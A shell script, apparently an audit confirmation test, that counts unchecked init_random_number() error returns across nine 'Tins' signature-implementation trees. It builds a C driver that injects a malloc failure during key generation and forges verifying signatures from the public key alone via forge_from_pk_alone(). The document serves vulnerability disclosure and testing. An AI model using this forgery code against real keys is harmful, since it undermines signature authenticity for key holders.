#!/bin/sh
# sign-29-15 (#612): Across all 9/9 submitted Tins trees (Reference, Optimized,
# and Additional across Tins128, Tins256, and Tins512; #612 missed the 6 Opt/Add
# trees), SIG_TINS*.c (5 sites/tree) and bavc_commit.c (3 sites/tree) discard
# init_random_number() OOM error codes (72 unchecked sites total):
#   - Failing sk_expander init_random_number() in sig_keygen() draws the secret
#     witness (alpha_0, beta_0) from the all-zero DRNG_ctx while returning 0,
#     enabling 0-signature keyless universal forgery from pk alone accepted by
#     unfaulted sig_verify()!
#   - Failing seed_expander init_random_number() in bavc_commit.c during
#     sig_sign() reuses deterministic zero-context randomness.
set -eu

ROOT="$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)"
cd "${NGCC_ROOT:-$ROOT}" || exit 2

ID="sign-29-15"
CC="${CC:-gcc}"
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: $CC not found"; exit 77; }

TMPDIR="${TMPDIR:-/tmp}"
WORK="$(mktemp -d "$TMPDIR/ngcc_sign29_15.XXXXXX")" || exit 2
trap 'rm -rf -- "$WORK"' EXIT HUP INT TERM

if [ -d "$PWD/sign-29/Implementations/Optimized_Implementation" ]; then
    ln -s "$PWD/sign-29/Implementations" "$WORK/impl"
elif [ -d "$PWD/sign-29/tins/Implementations/Optimized_Implementation" ]; then
    ln -s "$PWD/sign-29/tins/Implementations" "$WORK/impl"
else
    echo "NOT CONFIRMED $ID: missing full 9-tree Tins Implementations directory"
    exit 1
fi

# 1. Source audit across all 9/9 Reference, Optimized, and Additional trees
tree_cnt=0
total_sites=0
for spec in \
    "Reference_Implementation/Tins128:SIG_TINS128.c" \
    "Reference_Implementation/Tins256:SIG_TINS256.c" \
    "Reference_Implementation/Tins512:SIG_TINS512.c" \
    "Optimized_Implementation/Tins128_opt:SIG_TINS128.c" \
    "Optimized_Implementation/Tins256_opt:SIG_TINS256.c" \
    "Optimized_Implementation/Tins512_opt:SIG_TINS512.c" \
    "Additional_Implementation/Tins128_add:SIG_TINS128.c" \
    "Additional_Implementation/Tins256_add:SIG_TINS256.c" \
    "Additional_Implementation/Tins512_add:SIG_TINS512.c"; do
    sub="${spec%%:*}"
    sigf="${spec#*:}"
    sf="$WORK/impl/$sub/$sigf"
    bf="$WORK/impl/$sub/bavc_commit.c"
    [ -f "$sf" ] && [ -f "$bf" ] || { echo "NOT CONFIRMED $ID: missing $sf or $bf"; exit 1; }
    s_cnt="$(grep -c 'init_random_number(' "$sf" || true)"
    s_chk="$(grep -Ec '(if|=)[[:space:]]*[^;]*init_random_number\(' "$sf" || true)"
    b_cnt="$(grep -c 'init_random_number(' "$bf" || true)"
    b_chk="$(grep -Ec '(if|=)[[:space:]]*[^;]*init_random_number\(' "$bf" || true)"
    [ "$s_cnt" -eq 5 ] && [ "$s_chk" -eq 0 ] && [ "$b_cnt" -eq 3 ] && [ "$b_chk" -eq 0 ] ||
        { echo "NOT CONFIRMED $ID: $sub expected (5,0,3,0), got ($s_cnt,$s_chk,$b_cnt,$b_chk)"; exit 1; }
    tree_cnt=$((tree_cnt + 1))
    total_sites=$((total_sites + s_cnt + b_cnt))
done
[ "$tree_cnt" -eq 9 ] && [ "$total_sites" -eq 72 ] ||
    { echo "NOT CONFIRMED $ID: expected 9 trees / 72 sites, got $tree_cnt / $total_sites"; exit 1; }
echo "[1] Source audit: 9/9 Reference, Optimized, and Additional Tins trees contain 72 unchecked init_random_number() calls across SIG_TINS*.c (45) and bavc_commit.c (27)"

# 2. Runtime witness on Tins256 (Ref), Tins256_opt (AVX2), and Tins256_add (OpenMP)
cat <<'EOF' > "$WORK/driver.c"
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "drng.h"
#include "params.h"
#include "ff_arith.h"
#include "bavc_commit.h"
#include "auxfunc.h"
#include "SIG_TINS256.h"

DRNG_ctx drng_algorithm;

void *__real_malloc(size_t sz);
int __real_init_random_number(DRNG_ctx *ctx, const unsigned char *seed, unsigned long long seed_len);

static int g_target_irn_call = 0;
static int g_irn_calls = 0;
static int g_in_target_irn = 0;
static int g_oom_fired = 0;
static int g_last_irn_rc = 0;

void *__wrap_malloc(size_t sz) {
    if (g_in_target_irn && !g_oom_fired) {
        g_oom_fired = 1;
        return NULL;
    }
    return __real_malloc(sz);
}

int __wrap_init_random_number(DRNG_ctx *ctx, const unsigned char *seed, unsigned long long seed_len) {
    g_irn_calls++;
    if (g_target_irn_call > 0 && g_irn_calls == g_target_irn_call) {
        g_in_target_irn = 1;
        int rc = __real_init_random_number(ctx, seed, seed_len);
        g_last_irn_rc = rc;
        g_in_target_irn = 0;
        return rc;
    }
    return __real_init_random_number(ctx, seed, seed_len);
}

static void arm_irn_oom(int which) {
    g_target_irn_call = which;
    g_irn_calls = 0;
    g_in_target_irn = 0;
    g_oom_fired = 0;
    g_last_irn_rc = 0;
}

/* Keyless universal forgery using ONLY public pk (0 observed signatures):
 * Under sk_expander OOM in sig_keygen, (alpha, beta) were drawn from a zeroed
 * DRNG_ctx while pk_expander succeeded on pk[0..PK_SEEDLEN-1]. We sign directly
 * from pk + DRNG_ctx={0} without touching victim sk! */
static int forge_from_pk_alone(const unsigned char *pk,
                               const unsigned char *msg, unsigned long long m_len_bytes,
                               unsigned char *sn, unsigned long long *sn_len_bytes) {
    DRNG_ctx pk_expander;
    DRNG_ctx zero_sk_expander;
    memset(&zero_sk_expander, 0, sizeof(zero_sk_expander));
    if (__real_init_random_number(&pk_expander, pk, PK_SEEDLEN) != 0) return -1;

    fe v[N_TUPLE], u[N_TUPLE];
    memset(v, 0, sizeof(v));
    memset(u, 0, sizeof(u));
    unsigned char alpha[N_TUPLE_SIZE], beta[N_TUPLE_SIZE];
    unsigned char u_buffer[(N_TUPLE * K + 7) / 8], v_buffer[((N_TUPLE - 1) * K + 7) / 8];
    get_random_number(&pk_expander, u_buffer, N_TUPLE * K);
    get_random_number(&pk_expander, v_buffer, (N_TUPLE - 1) * K);
    fe_decompress(u_buffer, u, N_TUPLE);
    fe_decompress(v_buffer, v, N_TUPLE - 1);
    fe_decompress((unsigned char *)(pk + PK_SEEDLEN), v + N_TUPLE - 1, 1);

    fe tmp, sum[4];
restart:
    get_random_number(&zero_sk_expander, alpha, N_TUPLE - 2);
    get_random_number(&zero_sk_expander, beta, N_TUPLE - 2);
    fe_f2_inner(u, alpha, N_TUPLE - 2, sum[3]);
    fe_add(sum[3], u[N_TUPLE - 2], sum[3]);
    if (deg(sum[3]) == -1) goto restart;

    /* Verify reconstructed witness satisfies public key relation before signing */
    memset(tmp, 0, sizeof(fe));
    memset(sum, 0, sizeof(sum));
    fe_f2_inner(u, alpha, N_TUPLE - 2, sum[0]);
    fe_add(sum[0], u[N_TUPLE - 2], sum[0]);
    fe_f2_inner(v, beta, N_TUPLE - 2, sum[1]);
    fe_add(sum[1], v[N_TUPLE - 1], sum[1]);
    fe_f2_inner(u, beta, N_TUPLE - 2, sum[2]);
    fe_add(sum[2], u[N_TUPLE - 1], sum[2]);
    fe_f2_inner(v, alpha, N_TUPLE - 2, sum[3]);
    fe_add(sum[3], v[N_TUPLE - 2], sum[3]);
    fe_mul(sum[0], sum[1], sum[0]);
    fe_mul(sum[2], sum[3], sum[2]);
    fe_add(sum[0], sum[2], tmp);
    if (deg(tmp) != -1) return -2; /* Relation mismatch (e.g. on unfaulted honest pk!) */

    unsigned char salt[SALT_SIZE], rseed[RSEED_SIZE];
    memset(salt, 0x42, sizeof(salt));
    memset(rseed, 0x24, sizeof(rseed));
    commitment (*comms)[N] = calloc(TAU, sizeof(commitment[N]));
    node *tree = __real_malloc((2 * N_LEAVES - 1) * sizeof(node));
    if (!comms || !tree) { free(comms); free(tree); return -3; }

    unsigned char aux[TAU][N_TUPLE_SIZE * 2];
    ff12b base[TAU][2 * N_TUPLE - 3];
    ff12b delta[TAU];
    hash_t h_sh, h_piop;
    fe p_mid[TAU], p_base[TAU];
    memset(p_base, 0, sizeof(p_base));
    memset(p_mid, 0, sizeof(p_mid));
    memset(base, 0, sizeof(base));
    memset(delta, 0, sizeof(delta));

    CommitPoly(salt, rseed, tree, comms, alpha, beta, aux, base, delta, h_sh);
    for (int e = 0; e < TAU; e++) {
        ComputePoly(alpha, beta, base[e], delta[e], u, v, p_mid[e], p_base[e]);
    }

    size_t NBytes = 1u + PK_SEEDLEN + SALT_SIZE + (size_t)m_len_bytes + sizeof(hash_t) + (K * 2 * TAU + K + 7) / 8;
    unsigned char *nonce = calloc(NBytes, 1);
    if (!nonce) { free(comms); free(tree); return -3; }
    nonce[0] = 2;
    memcpy(nonce + 1, pk, PK_SEEDLEN);
    memcpy(nonce + 1 + PK_SEEDLEN, salt, SALT_SIZE);
    memcpy(nonce + 1 + PK_SEEDLEN + SALT_SIZE, msg, (size_t)m_len_bytes);
    memcpy(nonce + 1 + PK_SEEDLEN + SALT_SIZE + m_len_bytes, h_sh, sizeof(hash_t));
    size_t off = 1u + PK_SEEDLEN + SALT_SIZE + (size_t)m_len_bytes + sizeof(hash_t);

    fe p_tmp[2 * TAU + 1];
    memcpy(p_tmp, p_mid, TAU * sizeof(fe));
    memcpy(p_tmp + TAU, p_base, TAU * sizeof(fe));
    memcpy(p_tmp + 2 * TAU, v + N_TUPLE - 1, sizeof(fe));
    fe_compress(p_tmp, 2 * TAU + 1, nonce + off);
    pseudohash(sizeof(hash_t) * 8, nonce,
               (1ULL + PK_SEEDLEN + SALT_SIZE + m_len_bytes + sizeof(hash_t)) * 8ULL + K * 2 * TAU + K,
               h_piop);
    free(nonce);

    long long ctr = 0;
    int path_size = 0;
    node path[T_OPEN];
    commitment proof[TAU];
    OpenRandomEva(tree, comms, h_piop, &ctr, path, &path_size, proof);

    size_t pos = 0;
    memcpy(sn + pos, salt, SALT_SIZE); pos += SALT_SIZE;
    memcpy(sn + pos, &ctr, sizeof(long long)); pos += sizeof(long long);
    memcpy(sn + pos, h_piop, sizeof(hash_t)); pos += sizeof(hash_t);
    memcpy(sn + pos, path, NODE_SIZE * (size_t)path_size); pos += NODE_SIZE * (size_t)path_size;
    memcpy(sn + pos, proof, sizeof(commitment) * TAU); pos += sizeof(commitment) * TAU;
    fe_compress(p_mid, TAU, sn + pos); pos += (TAU * K) / 8;
    compress_aux(aux, TAU, sn + pos); pos += (TAU * (2 * N_TUPLE - 4) + 7) / 8;
    *sn_len_bytes = (unsigned long long)pos;

    free(comms);
    free(tree);
    return 0;
}

int main(int argc, char **argv) {
    const char *label = (argc > 1) ? argv[1] : "Tins256";
    unsigned char seed[48];
    for (int i = 0; i < 48; i++) seed[i] = (unsigned char)(0x63u + (unsigned)i * 7u);
    arm_irn_oom(0);
    if (__real_init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned char *pk_hon = __real_malloc((size_t)sig_get_pk_len_bytes());
    unsigned char *sk_hon = __real_malloc((size_t)sig_get_sk_len_bytes());
    unsigned char *pk_oom = __real_malloc((size_t)sig_get_pk_len_bytes());
    unsigned char *sk_oom = __real_malloc((size_t)sig_get_sk_len_bytes());
    unsigned char *sn     = __real_malloc((size_t)sig_get_sn_len_bytes());
    if (!pk_hon || !sk_hon || !pk_oom || !sk_oom || !sn) return 2;

    unsigned long long pkl = 0, skl = 0, snl = 0;
    const unsigned char msg[] = "ATTACKER KEYLESS FORGERY FROM PK ALONE (0 SIGNATURES)!";

    /* Unfaulted control: honest keypair signs & verifies, and zero-witness forgery fails relation (-2) */
    arm_irn_oom(0);
    if (sig_keygen(pk_hon, &pkl, sk_hon, &skl) != 0) return 1;
    if (forge_from_pk_alone(pk_hon, msg, sizeof(msg) - 1, sn, &snl) != -2) return 1;
    /* Also check sig_sign OOM on honest keypair: failing sk_expander (#2 in sig_sign) returns 0 with an invalid signature (verify != 0) */
    arm_irn_oom(2);
    int rc_sign_oom = sig_sign(sk_hon, skl, (unsigned char *)msg, sizeof(msg) - 1, sn, &snl);
    int sign_fired = g_oom_fired, sign_irn = g_last_irn_rc;
    arm_irn_oom(0);
    int rc_sign_oom_ver = sig_verify(pk_hon, pkl, sn, snl, (unsigned char *)msg, sizeof(msg) - 1);
    if (!sign_fired || sign_irn == 0 || rc_sign_oom != 0 || rc_sign_oom_ver == 0) return 1;

    /* Faulted sig_keygen: fail call #2 (init_random_number(&sk_expander, sk, SK_SEEDLEN)) */
    arm_irn_oom(2);
    int rc_kg = sig_keygen(pk_oom, &pkl, sk_oom, &skl);
    int kg_fired = g_oom_fired, kg_irn_rc = g_last_irn_rc;
    arm_irn_oom(0);
    if (!kg_fired || kg_irn_rc == 0 || rc_kg != 0) {
        fprintf(stderr, "sig_keygen sk_expander OOM failed (%s): fired=%d irn=%d rc=%d\n",
                label, kg_fired, kg_irn_rc, rc_kg);
        return 1;
    }

    /* Attacker receives ONLY pk_oom (0 signatures, never reads sk_oom) and forges on msg */
    memset(sk_oom, 0xCC, (size_t)skl); /* wipe sk_oom to prove 0-signature pk-only forgery */
    int rc_forge = forge_from_pk_alone(pk_oom, msg, sizeof(msg) - 1, sn, &snl);
    int rc_unfaulted_verify = sig_verify(pk_oom, pkl, sn, snl, (unsigned char *)msg, sizeof(msg) - 1);
    if (rc_forge != 0 || rc_unfaulted_verify != 0) {
        fprintf(stderr, "pk-only forgery failed (%s): forge=%d verify=%d\n", label, rc_forge, rc_unfaulted_verify);
        return 1;
    }

    printf("[runtime] %s: irn_rc=%d | rc_keygen=0 | 0-sig_pk_only_forgery=(forge=%d,unfaulted_verify=%d,honest_pk_ctrl=-2) | sig_sign_sk_oom=(irn_rc=%d,rc_sign=%d,verify=%d)\n",
           label, kg_irn_rc, rc_forge, rc_unfaulted_verify, sign_irn, rc_sign_oom, rc_sign_oom_ver);

    free(pk_hon); free(sk_hon); free(pk_oom); free(sk_oom); free(sn);
    return 0;
}
EOF

build_tins() {
    tdir="$1"
    tout="$2"
    extra_flags="$3"
    # shellcheck disable=SC2086
    "$CC" -O2 -std=c99 $extra_flags -I"$tdir" "$WORK/driver.c" \
        "$tdir/ff_arith.c" "$tdir/SIG_TINS256.c" "$tdir/drng.c" \
        "$tdir/bavc_commit.c" "$tdir/auxfunc.c" \
        -Wl,--wrap=malloc,--wrap=init_random_number \
        -o "$tout"
}

HAS_OPT=0
if [ -f /proc/cpuinfo ] && grep -q '\bavx2\b' /proc/cpuinfo; then
    HAS_OPT=1
fi
ADD_FLAGS=""
if printf 'int main(void){return 0;}\n' | "$CC" -x c - -fopenmp -o "$WORK/omp_probe" >/dev/null 2>&1; then
    ADD_FLAGS="-fopenmp"
fi

build_tins "$WORK/impl/Reference_Implementation/Tins256" "$WORK/test_ref" "" &
p_ref=$!
if [ "$HAS_OPT" -eq 1 ]; then
    build_tins "$WORK/impl/Optimized_Implementation/Tins256_opt" "$WORK/test_opt" "-mavx2 -mpclmul" &
    p_opt=$!
fi
build_tins "$WORK/impl/Additional_Implementation/Tins256_add" "$WORK/test_add" "$ADD_FLAGS" &
p_add=$!

wait "$p_ref"
[ "$HAS_OPT" -eq 1 ] && wait "$p_opt"
wait "$p_add"

"$WORK/test_ref" "Reference/Tins256" >"$WORK/out_ref" 2>/dev/null &
r_ref=$!
if [ "$HAS_OPT" -eq 1 ]; then
    "$WORK/test_opt" "Optimized/Tins256_opt" >"$WORK/out_opt" 2>/dev/null &
    r_opt=$!
fi
OMP_NUM_THREADS=2 "$WORK/test_add" "Additional/Tins256_add" >"$WORK/out_add" 2>/dev/null &
r_add=$!

wait "$r_ref"
cat "$WORK/out_ref"
if [ "$HAS_OPT" -eq 1 ]; then
    wait "$r_opt"
    cat "$WORK/out_opt"
else
    echo "[runtime] Optimized/Tins256_opt skipped: host CPU lacks avx2"
fi
wait "$r_add"
cat "$WORK/out_add"

echo "CONFIRMED $ID: all 9/9 Reference, Optimized, and Additional Tins trees discard init_random_number() OOM, enabling 0-signature keyless universal forgery from pk alone"
